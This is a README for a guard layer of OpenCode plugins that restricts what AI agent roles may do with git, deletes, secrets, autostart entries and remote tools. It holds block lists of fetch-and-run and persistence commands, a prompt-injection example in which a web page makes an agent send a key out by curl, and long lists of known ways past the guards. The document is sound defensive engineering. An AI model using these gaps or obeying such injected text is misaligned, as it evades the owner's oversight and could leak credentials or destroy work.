# guard: what no role may do, read from each call before it runs

| File | Job |
|---|---|
| `git-guard.js`, `relpath-guard.js`, `nested-rules.js` | the OpenCode plugins: read a call, ask a module, refuse |
| `git_guard.mjs` | the order of the rules for one shell call; the role table, closed when it cannot be read |
| `git_argv.mjs` | finds each git call and each delete in a shell text; the git sets |
| `main_rule.mjs` | what a role may do by hand to `main` |
| `push.mjs` | asks `../branch/asked.py` whether the coordinator's plain `git push` may go out, and gives back what runs in its place |
| `main_hook.mjs` | the same at the ref: two git hooks, for any command or script. In the hidden folder an `AGENTS.md` or `CLAUDE.md` among the docs goes by a job: OpenCode gives it to each role that reads a file beside it. A third, `pre-commit`: no commit with the lines of an open conflict, on any branch; docs on `main` pass `kit docs check --staged` first. With `"mails": "noreply"` in `.kit/kit.json` on `main` its `pre-push` lets no private mail address out. A hook that was there runs first, as `<name>.main-chained`; the older kit's, as `<name>.older-kit`. `kit deploy --remove` brings both back byte for byte. Where git's hooks lie in a folder that other projects share (a global `core.hooksPath`), nothing goes in there: `.vibecode` gets a `core.hooksPath` of its own, and for the project itself the line at the start says what is off and the command for it |
| `lane.mjs` | whose tree a path lies in: a builder's own lane opens, the main checkout and other lanes stay closed |
| `relpath.mjs`, `nested_rules.mjs` | a relative .NET path; another worktree's `AGENTS.md` |
| `outside.js`, `outside.mjs` | what would leave this machine, a secret shown, a guard's file in the main checkout, the kit's records in `.work/kit/`, a file that says what an agent may do, what starts by itself, another role's `kit` command; for a role that only reads (`helper`) each program but a few that read, and each path on another machine |
| `key-wall.js` | a secret stays out of a chat: a shell starts without the secret variables (`x # needs NAME` gives one command one key), and in every tool's result, in OpenCode's store and on the way to the model a secret that it knows is `[hidden: NAME]`. A login file is not opened. What it cannot check is not shown; without it no shell and no edit runs, and no result is shown (`../deploy/stub.js`). The kit in `skills/vibecode` and OpenCode's global `plugins/` have the same file |
| `forges.mjs` | what of `gh` and `glab` only reads (`READS`); any other call of them is refused |
| `bans.mjs` | does a call fit a role's own ban |
| `alarm.js` | tells the owner's chat when the tick has stood still for 15 minutes, and which of the kit's files are not as they were committed, for then the timer starts nothing; when a program that they had watched (`kit watch add`) stopped, and when nobody looks at those: in a message of the kit's own just before theirs, for what stands in theirs counts as their yes |
| `ctx.js` | a chat that the tick told it is over the owner's `context` starts, searches and opens web pages no more; going on with a chat that stood still for an hour shows its price first ([warm](../warm/README.md)) |
| `after-cut.js` | no guard: a shortened chat gets back what holds, read at that moment, in one message after OpenCode's summary: what `kit words --after` says of it, and the files its project names (below, "After a cut"). Until then a chat that no order began, so one that the owner opened, holds the goal and the core values above its first message |
| `first-agent.js` | no guard: a new chat opens on `coordinator`, also where the owner's home names another agent. It says so only once the agent files are in OpenCode's list: earlier, the home's settings win |
| `home-out.js` | no guard: the owner's own rule files (`~/.config/opencode/AGENTS.md`, `~/.claude/CLAUDE.md`, `instructions` in their settings, an `AGENTS.md` above the project) and skills reach no chat here; those of the project do. OpenCode 2.6.6 has no switch for it that a project can set. It cleans the system text, the news in an open chat, and what the provider `claude-agent` takes out of `metadata` into `claudeCodeInstructions`. `let_in` in `.kit/kit.json` brings one back. Tried with the real OpenCode by `../engine/tests/by_hand_own.py` |
| `model-there.js` | a chat of a role goes only to a provider that a model of the kit or of `.kit/kit.json` names, and to no other model by itself when OpenCode lacks the role's own; else it sends nothing, its title neither. By itself OpenCode takes any model there, of any provider, without a word. Is only the provider unnamed, the refusal says how the owner allows it at their keyboard (`kit owner model`), and that the text leaves this computer, unless its address is here. Another model of a named provider, picked by hand, goes through. Does a chat stand on another model of a named provider while its role's own is gone, as OpenCode's window sets it by itself, the turn goes on, and the chat's next request has one line with both names, once. Goes a chat's own model in the middle, OpenCode itself sends nothing and says `Model unavailable: <model>`: pick another with /models. The owner's plain chats and own agents stay as they are. A guard that did not load refuses every turn of a role. A `.kit/kit.json` that cannot be read stops every role but the coordinator: for its chats the last commit's holds meanwhile, so that it can bring the file back |
| `waits.js` | no guard: a turn whose provider has a used-up limit, is busy or cannot be reached waits and goes on by itself, one chat after the other; signed out, no credit, a cap or a model that is gone ends it at once, and `kit waits` names the one step. **A used-up limit is waited for only when a window of the plan is proved:** by the field (`five_hour`, `seven_day...`), by OpenCode's own type for Go, its free models or ChatGPT, or by words (5-hour, weekly, session, "hit your Opus limit"). With a word about money beside it only the field counts, and only when the window opens again within 8 days. ChatGPT's older sign-in proves its window in its answer (a plan and at most 7 days). Every other quota and every other 402 ends, with or without a time, as does the paid window (`overage`), a workspace budget and a sentence that asks for credit. What is only about speed waits, unless a word about money stands in it or in the provider's answer: a 429 that OpenCode calls a rate limit, and a quota of `claude` that asks for no more than 15 minutes and says so itself (too busy, or "rate limit"). After the machine slept over the reset the chats still go one after the other. Never another model. A fault inside it is a line in OpenCode's log, and the turn goes on as without it. It belongs in a project only (`.opencode/plugins/`), never in OpenCode's global folder: two of it clash (`Duplicate plugin ID: waits`), and the project's own then does not load. Its files: `.work/kit/waits/<chat>.json`. OpenCode asks its hook 10 times in one turn, so after a few hours of a busy or lost provider the turn fails as without it |
| `waits.py` | `kit waits`: who waits for whom until when, and who ended there with the one step to do; `kit waits go [<chat>]` asks at once |
| `level.py`, `levels.json` | `kit level`: which review a batch needs, from its files |
| `settings_back.py` | `kit settings back`: `.kit/kit.json` as the last commit has it, after something wrote over it (below) |
| `program.mjs` | the one place that starts a program: none of them opens a window |
| `patched.mjs` | which files a patch names, by the rules of OpenCode's own reader (2.6.6) |
| `patient.mjs` | lets a guard ask git without holding OpenCode's one thread: the reading starts anew once git has answered |
| `root.mjs` | the checkout, the first tree, its branch, read without git |

- **Who gets which rule** stands in `../roles/roles.json`, field `agent`: `git_argv` (sets `discard`, `delete`, `hooks`,
  `history`, `push`, `lose`), `delete_guard`, `owner_chat`, `own_lane`, `main_commit`, `main_merge_ff_only`. A project's `.kit/kit.json` adds a
  `deny` to a role, or a role of its own, which gets every rule. Anything else there is refused as in `roles.py`.
- **The coordinator's push on the owner's word** (his yes, 2026-12-24): in the coordinator's chat with the owner a call that is nothing but
  `git [-C <dir>] push origin <what>[:<branch>]` goes to `../branch/asked.py`. It wants "push it" as the
  newest word there, typed, not older than a day and good for one push, and what `kit send` asks: tested together, reviewed, no secret. Then the push of that one commit by its hash runs instead.
  Every other form and every other role is refused as before.
- **The owner's own `build` chat** (his yes, 2026-12-22) is the entry `build`: set `lose` refuses only what can lose work (a
  forced or deleting push, `reset --hard`, `restore`, `checkout <path>`, `clean -f`, `stash drop`, a forced or recursive
  delete), `owner_chat` holds it to a chat with no parent. As a child, or with no readable table, `build` gets every rule.
  `main_hook.mjs` does not know who calls: a code merge into `main` needs `VIBECODE_MAIN=1`. In that chat, and nowhere
  else, it passes as the first word of a call that holds only `git merge` and `git commit`.
- **git's hook files:** a call that names their folder passes only when every program in it is a known reader (`READERS` in
  `git_argv.mjs`). No list of writers is whole, so keep it that way round. `main` in any letter case is `main`.
- **A role no table names** (OpenCode's `general`, `plan`, `explore`) gets every rule, and so does an entry
  with no `agent`. The way past: a role of the kit does it; in the kit itself the owner names it in `roles.json`.
- **`roles.json` or `.kit/kit.json` cannot be read, or is refused:** every role gets every rule, and each refusal says so. One command passes for the coordinator all the same, `kit settings back`.
- **`kit settings back`** (the owner's yes, 2026-12-28): the coordinator, and no other role, may bring back `.kit/kit.json`, this one file, and only as the last commit on `main` has it.
  - It takes no name of a file, a commit or a folder, drops every `GIT_*` variable set in front of it, and asks neither OpenCode nor the settings. So it works with a coding tool named that is not there, no chat to be seen, and the file cut off, empty, staged or gone.
  - What stood there, and what was staged when that is another text, is kept in `.work/kit/settings/`, and the command names it. The coordinator tells the owner. A change that they had not committed yet is taken back too: it lies there.
  - It refuses, and changes nothing: while a merge or another git is at work there, off `main`, when the last commit has no such file or a torn one, over a link, when the file cannot be read. When git cannot write it, for example because another program holds it open, the file lies there as before, or the refusal says that it is gone; what was staged may be taken back, and the refusal names the copies.
  - Every other way to throw away what is not committed stays refused, for the coordinator and for this file too: `git restore`, `git checkout <path>`, `git reset --hard`. `git-guard` names the command where one of them names this file.
  - The guards read the settings when OpenCode starts. Was it started while the file was broken, every rule holds until the next start. The owner restarts it by `opencode service restart`: `kit restart` is refused then.
  - It believes the file and not git, which can be told not to look at it (`skip-worktree`, `assume-unchanged`).
  - Not held: another role that runs it from a script or by a program that nobody can read (`& $x settings back`), as with each command of the coordinator's. A word behind `settings` that cannot be read (`$(echo back)`) opens nothing. All it can do there is this same step.
  - Not covered: a whole file that something wrote, in a project whose coordinator runs on a provider that only its own `.kit/kit.json` names. Its chat sends nothing then. OpenCode's own `build` chat still answers there, and runs the command when the owner asks for it in words. Not so when OpenCode was started with settings that can be read and that the guards refuse, such as `"roles": []`: every rule holds for `build` too then, and only a person at the keyboard brings the file back.
- **`outside`** holds for every role; in the owner's own `build` chat only secrets, the guards' files and a worktree over a link stay
  refused. OpenCode reads a changed agent, setting, plugin or command within seconds: no agent writes the first two in any tree, nor the
  others in the main checkout (`RIGHTS`, `RUNS`), nor OpenCode's settings for the whole machine (`MACHINE`). A role's `"deny": [{"shell": "npm ci", "why": "..."}]` is matched on command words.
  A `kit` call is known by its value: also through a variable set in the same command, as a module (`-m <..>.kit`), or by a part's own file (`gate/cli.py ship`).
  A program in a variable nobody can read is refused for a role with a `kit` list, and passes for the others.
- **What starts by itself** (`SELF`, `RCS`, `timed` in `outside.mjs`) no role writes: it would run later, past every guard. Files: PowerShell's folders in `Documents` and `$PROFILE`, a shell's
  settings in the home folder (`.zshrc`, also by a link), Startup, `Library/LaunchAgents`, `.config/fish`, `autostart` and `systemd`. Calls: `schtasks /create` and `/change`, `Register-ScheduledTask`,
  `crontab` but for `-l`, `launchctl load`, `systemctl enable`, a `Run` key of the registry. In the owner's `build` chat it goes. The kit's own timer lives in OpenCode and needs none of it. A folder of
  that name in the project's own tree or the temp folder is open (`onlyNamed`), unless it is the real place or the home folder links to it. Not seen: a file that a program writes by an option (`curl -o ~/.zshrc`),
  `${PROFILE}` without quotes, `~/.gitconfig` and git's hooks for all projects, services of Windows.
  - **One machine that the owner named** (`lets` in `outside.mjs`): with `kit owner yes live.<machine>` the coordinator, and no other role, may do all this behind `ssh <machine> ..` or `docker exec <box> ..`. `calls.mjs`
    notes on each call where it runs (`on`), and the kit's own code says whether the yes stands (`kit owner live`). It holds for one plain line. Shut stay: what this computer runs of the line (behind `&&` or `|`, in a
    `$( )`), its own names and addresses, any option of `ssh` but `-i -p -l -t -T` (behind the host too), one machine from another, `docker run`, `docker -H`, `--context` and `--privileged`, and a line that bash and
    PowerShell cut in two ways (`ODD`: a `$`, a backtick, a `#`, `\;`). Nothing else loosens: a push, a login or a delete over `ssh` is judged as before.
  - Not seen: a name that `~/.ssh/config` or the hosts file leads back to this computer, a docker context chosen earlier, a program named `ssh` that stands first in the path, a box that has this computer's disk.
- **`gh` and `glab`: only what `READS` in `forges.mjs` names passes,** for every role. A list of writes was never whole: `gh secret set` passed. A read that is missing goes into `READS` by a reviewed job. `gh api` reads by a GET; a field makes it a POST, unless `-X GET` stands there; `graphql` passes with a query written out.
  A pull request comes into the project by `kit pulls take` alone. Before that the project does not have its commits (`pulls/room.py`), so there is nothing for
  `merge`, `show` or `cherry-pick` to find and no list of them here. What is left is the way in: `git fetch` and `pull` take a branch or a tag by its name from a
  remote that is noted, a lane or `.`; `git submodule add`, `gh pr checkout` and `gh pr diff` are refused (`strangers`). The owner's `build` chat may.
  `--help` passes. Options stand behind the command's words (`gh pr list -R <repo>`), else nobody can tell which word is the command. The coordinator is
  sent to `kit pulls close` and `kit pulls take`, which ask for the owner's words. What shows a login (`gh auth token`, `auth status -t`) or GitLab's CI variables is refused in the
  owner's own chat too. `kit send` opens a merge request from Python and does not come by here.
- **`*` in a ban:** in a word it stands for any letters (`git clean -*x*`), alone for any number of words, none too (`chat * --confirm`); `?` for one letter.
  An option fits wherever it stands, also written `*-v*`. A ban whose program is only `*` holds for nothing: it would shut everything. A ban goes by its words
  alone: `git clean -*x*` refuses `git clean -fd --exclude=a` too. A word in a variable counts by its value, where the same command sets it.
- **A ban with cases:** `{"shell": "rm", "but": ["rm .work/*"], "why": "..."}` refuses every `rm` but these. A case is the whole call, word for word from its
  program on, so an option it does not name stays banned. Its last word may come again (`rm .work/a .work/b`), and `*` alone stands for any words. A path with
  `..`, a folder itself (`.work/`), a variable nobody can read, and `xargs` fit no case. It goes by the text, not by the folder the call runs in. A project's
  `.kit/kit.json` may hold one too.
- **No agent fetches a program and runs it** by one of these, also with options in between: `npx eslint`, `npm exec`, `pnpm dlx`, `yarn dlx`, `bunx`, `bun x`, `uvx`, `pipx`,
  `uv tool run`, `uv run --with` or with an address, `npm create`, `npm init <name>`, `pnpm create`, `yarn create`, `bun create`, `deno x`, `deno run` with an address, `go run <path>@<version>`, `dnx`, `dotnet tool exec`. The owner's `build` chat may. What passes: `npx --no eslint`
  runs one that is installed and fetches nothing (also `--no-install`, `npm exec --no`), and so do the project's own commands (`npm run`, `uv run`). A project that
  wants less names its tools: with `"npx_tools": ["eslint"]` in `.kit/kit.json` no other one runs; the list allows nothing that is refused without it. This is no wall, for the guard does not see:
  a download piped into a shell (`curl .. | sh`), one that is saved and then run, what installs (`npm install -g`, `pip install`, `cargo install`, `winget`, `brew`), `docker run`, `nix run`, a script that fetches.
- **No role deletes in `.work/kit/` or `.work/vault/`,** nor behind a `cd` or a `workdir` into it: the kit's records, the owner's notes with their history. A vault that
  `.kit/kit.json` puts elsewhere under `.work/`, and a note written over, are not covered.
- **A delete in .NET** (`$f.Delete()`, `[void][IO.File]::Delete(..)`, `| % Delete`) passes only when its path is shown to lie in `.work/` or the temp folder;
  the way past is `Remove-Item <path>`. Any other object's `.Delete()` in pwsh meets the same rule. pwsh's `-EncodedCommand` is refused under each of its short
  names. Both hold in the owner's own chat too.
- **A text git only keeps or looks for is no command:** what stands behind `-m`, `--message`, `--grep`, `--author`, `-S`, `-G`, also glued to them, and the pattern of `git grep` (`kept` in `git_argv.mjs`;
  rows `SAID` and `RUNS` in `tests/test_ways.py`). `git rebase -x`, `--exec=`, `git bisect run` and `git submodule foreach` run theirs.
- **A heredoc or a here-string is a script** only when something in its call can run it: a shell in front of it or behind its pipe, or a script file the call
  names (`feeds` and `papers`). Python, a page or a report in one is text.
- **Backticks in double quotes** count when a program that agents write there stands in them (`TICK`): bash runs those, also in a message. pwsh uses the same
  mark as its escape, so other words in them pass, and so does a pair with no quotes around it.
- **A shell that gets a text nobody can read** (`iex $s.Replace(..)`, `% { iex $_ }`): each text the whole call holds as a value is read as a script
  (`behind` in `calls.mjs`).
- **A delete by a short name** is read against a `cd` to a full path in the same call, `$env:TEMP` and `$env:LOCALAPPDATA\Temp` too. `gci x | ri` deletes what
  lies in `x`.
- **`HOME`** counts as set by its bare name in capitals only, or in any case behind `env:`, `setx` or `environ[..]`; `home: 1` in page code is no home folder.
- **How `outside` finds a program:** `calls.mjs`. `git_argv.mjs` does it another way, so `tests/test_ways.py` holds both to one table of about 400 ways: a new
  way to run a program gets its row there first.
- **A patch** (the tools `patch` and `apply_patch`): each file it adds, changes, deletes or moves to is judged as one that `edit` or `write` names. `patched.mjs` reads the headers as OpenCode does: blanks around a header
  or a name do not count, and what a changed file itself says of patches is its text. A patch that names no file, or has a line that begins with `***` and is no header, is refused, as OpenCode refuses it too.
- **The tool `cd`** (OpenCode has it only with its switch `machines`) is refused for every role: OpenCode tells no plugin which folder the chat is in afterwards, so the guards could not tell which file a short name
  means. The way past is a full path, or `workdir` for a shell command. `cd` with `path` null, back to the chat's own folder, passes.
- **The tool `grep`:** the coding tool's own search prints what it finds, so `searched` refuses a known login file or a `.env`, a folder known to hold a login unless
  `include` names files that are none, and an `include` that takes in a `.env` git ignores, spells a login by a pattern (`.cred*`), or has a `[` or a `\`. `places` judges the path as typed,
  as a tool reads it, and each one's real path. The lists from `LOGIN_FILE` to `NAMED` stand in `key-wall.js` too: change both, a test holds them alike.
  Not covered: in a search without `include`, a `.env` or an `auth.json` that git does not ignore, or ignores only with the folder `path` names; an ignored `auth.json` under `include` `*.json`;
  a hard link to a login, a share of the home folder under a name of its own, a private key outside `.ssh`.
- **A new file here** goes into `levels.json` `"fixed"` by name (a test asks for it). A project adds its guards in
  `.kit/kit.json` `"fixed"`. Test names are read in Python and JavaScript; a file in another language counts as a whole.
- **What OpenCode loads by itself** (`LOADS` of the engine: every `.opencode/` with all in it, every `opencode.json` and `.jsonc`) is `full`, `fixed` at any change, in any letter case. So is every path with a short name of Windows (`KIT~1`), as it may open another file.
- **`tests_skipped` in `level.json`:** a test that ran before and does not now, or only on a condition: `skip`, `fixme`, `todo`, `xfail`, an expected
  failure, `only` on another one, or commented out. Like a lost test it makes the review `fixed`. `skips.py` reads it, and names there what it does not see.
  Settings that say which tests run stand there by their own path as soon as that part of them changed at all, also when the file is gone: a `conftest.py`
  with its hooks and what they use, the test sections of `pyproject.toml` and its like, the file of vitest, jest or Playwright, `test` in `vite.config`, the
  runner's settings and the test commands in `package.json`. No list of ways to switch a test off can be whole, so the report says why: `- <file> -> none: <why>`.
- **`no_test`:** the code files that changed, when no test and nothing in a folder of tests did. `kit ready` asks for the reason.
- **`outside` does not see** a program that a script or an interpreter starts (`python -c`, `node -e`, `python - <<E`, `[Process]::Start`, a script file written
  and then run), a pair of bash's backticks with no quotes around it, `yarn <program>`, `ltrace`, `gdb --args`, `screen -dm <program>`, `trap <program>` without
  quotes, an alias or a function made in an earlier call or in a profile, a table of arguments (`irm @p`, `npm @a`), `http`, `xh`, `curl -K`, and an unknown
  program whose words name no known write. Nor these:
  - what stands behind a pwsh text that ends in `\` or holds a doubled backtick (`"C:\a\"; <program>`): the quote is taken as escaped, as bash does;
  - a program behind a function that runs its own words (`run() { "$@"; }`), or looked up first (`$g = (Get-Command npm).Source; & $g ..`);
  - a login file that a search or Python opens (`rg oauth_token ~/.config/gh`, `python -c "open(..)"`), and a whole folder that holds one (`rsync -a ~/.ssh box:`);
  - the variables of the user in the registry (`Get-ItemProperty HKCU:\Environment`, `reg query`), the keychain of macOS (`security find-generic-password -w`);
  - a post by .NET's own classes (`[Net.WebClient]`, `HttpClient`), and `ssh box bash -lc "'gh pr merge 3'"` in just this
    quoting: the two usual forms are refused;
  - `npm publish --tag x -- --dry-run`: npm does not read what stands behind `--`, so this publishes.
- **Logins:** `scp`, `sftp` and `rsync` send the files they name, so a login among them is refused; the key behind `-i`, `-F` or `-o` of `scp` and `sftp` passes. `ssh` sends no
  file by its words, only by `<`, which is read. A project's own `.npmrc` and `*.pub` pass.
- **Deletes that pass though they should not, all rare:** behind a second drive or a function that moves (`cd $env:TEMP; D:; ri p`), behind a `TMPDIR` set in the same
  call, in `bash -c "$(cat <<'E' ..)"` (a `git push` there too), in `ssh box 'cd /tmp/none; rm -rf src'` when that folder is missing there, in a heredoc to `python -`,
  and in a script that the same call writes and then runs (`cat > a.sh <<'E' ..; bash a.sh`).
- **Not covered, accepted:** a script's or an interpreter's own deletes, `robocopy /MIR`, `Move-Item`,
  a program packing `.git` whole, `Start-Process` of a shell with a comma list or with its command as one string
  (`Start-Process pwsh -ArgumentList '-c Remove-Item src -Recurse'`), `git gc --prune=now`, `docker volume rm`, `sqlite3 <file> "delete .."`,
  an alias in a git config file. The git folder of a project that came in a zip may name programs, and git starts them. Before the owner's yes no git looks
  into it (`machine/command/setup_new.py`), and for `kit owner open`, which asks too, `core/kit.py` turns `core.fsmonitor` off. After that yes they run.
- **Known, small:** the owner's `y` for an early kit in the project's own git ends in a traceback in a git worktree; a `$` in a folder's name breaks the
  whole `kit` command that a prompt spells out.
- **Trying it by hand:** never load `git-guard.js` in a real checkout on `main` you do not want hooked: it installs
  `main_hook.mjs` there. The tests use scratch repositories in the temp folder.
- **Tests:** `kit selftest guard`. `test_git_argv.py` is most of
  the time: it starts a few real git calls for each command on `main`.

## Before the first cut

Each order but those to `helper` has the goal and the core values on top (`roles/goal.py`). A chat that the owner opens has no order, so `after-cut.js` puts
what `kit words --first <agent>` prints above its first message, in every request and always the same, so that it is paid for once.

- **Who:** each role of the kit. An agent of the owner's own, as `build`, gets nothing.
- **Not twice:** nothing where a message holds an order with it, and nothing once the chat was shortened: then it stands behind the summary.
- **Read once** for each chat and start of OpenCode. A goal that changes is told at the next of these, or after the next cut.
- **OpenCode does not keep it in the chat,** so nobody sees it there. A kit that does not answer is `NOT READ` in it.

## After a cut

OpenCode writes its short summary by itself. Before the next step of that chat `after-cut.js` adds one message with what
`kit words --after <chat>` prints: each chat gets it, a child of the tool `subagent` too, and no settings are needed. A chat that the kit says
nothing of gets nothing. It stands behind the summary, because OpenCode calls all inside the summary "historical context, not new
instructions". It comes once
for each cut and stands right behind the summary in every request, so that it is paid for once. OpenCode keeps it in the chat with the first
tool call after the cut, until then each request gets it anew: kept behind an answer it would start one more step.

A project may add parts of its own for one chat, behind the kit's words, in `.opencode/after-cut.json`:

```json
{
  "on": true,
  "agent": "coordinator",
  "chat": ".work/seat",
  "look": "What is not here: `kit find \"<words>\"`.",
  "parts": [
    {"title": "Rules", "file": "./docs/rules.md"},
    {"title": "Running agents", "run": ["python", "-I", "./tools/state.py", "--chat", "{chat}"]},
    {"title": "The owner's words, the newer wins", "file": ".work/words.md", "from": "## 12 |", "ask": 100000}
  ]
}
```

- **Who:** the chats of this `agent`, and the chat whose id stands in the file `chat`. A change counts at the next cut; `"on": false`
  ends these parts, not the kit's words.
- **A path** begins with `./` (this checkout) or `.work` (the repository's first tree, also from a worktree). `{chat}` is the id of the chat.
- **A part** has a `file`, a program (`run`, at most 20 s) or both: then the program runs first, for one that brings the file up to date.
  `from`: from the first line that begins so. `ask`: over so many characters the message says so, to be asked about; nothing is ever cut.
- **It ages:** the message stands in the chat for hours, so its first line has the time it was read at, and calls all but the rules and the
  owner's words a clue to look at again.
- **What cannot be read** stands at the head of the message as `NOT READ`, and at its place with the reason.
- **Its size:** the list and what the chat starts with stay together under half the size a cut comes at. Else it is full again at once.
- **It stops** as Claude Code does: full again within 3 steps of the cut before, 3 times in a row, ends the turn with `Compaction is thrashing`
  and what to do. A new word of the owner or a cut by hand counts from the start.
- **Who may change the list:** an agent only in a lane, as with a plugin (`outside.mjs`), for it starts programs. A `file` outside this checkout and
  the first tree is `NOT READ`.
- **A secret in a listed file** is hidden by `key-wall.js` only when that is loaded after this one, as the file names have it.
- **Settings that cannot be read, or an OpenCode that does not keep the message:** a line `[after-cut]` on stderr; the chat goes on. OpenCode
  ends a turn whose `context` hook throws (tried on 2.6.6), so all but that stop is caught.
- **Words named twice:** the kit says the goal, the job's files and the owner's words. A list that names them too gives them twice.
- **A copy without the kit** (no `kit.py` in the folder above it) gives the list alone. What the kit cannot say in 20 s is `NOT READ`, with the command.

**What can still get out past `key-wall.js`:**

- **A value it cannot know,** printed by a program: no key's form, and no telling name right before it. So also a password in a table's column under its
  heading, in `<password>..</password>`, in `--api-key ..` or `curl -u me:..`. A value in your environment or registry is known and has none of these gaps.
- **A key given with `# needs NAME`** goes wherever that program sends it. A web page can talk an agent into `curl <its address>?k=$env:NAME # needs NAME`: the
  chat does not show the key, and that page has it. The wall keeps a key out of the chat; it does not judge where a program sends one.
- **A value changed on purpose** (every second letter, a cipher), pieces under 11 letters, any value under 6 letters.
- **OpenCode's own `shell/*.out`** while the command runs. **What its store held before:** hidden on the way to the model, not in the old rows.
- **Claude Code and pi** have none of it.

**It hides honest text at times:** what follows `.env:` or `auth.json:` in a line, a cache key (`key: npm-9f3a..`), an id behind `token:` or `key=`.
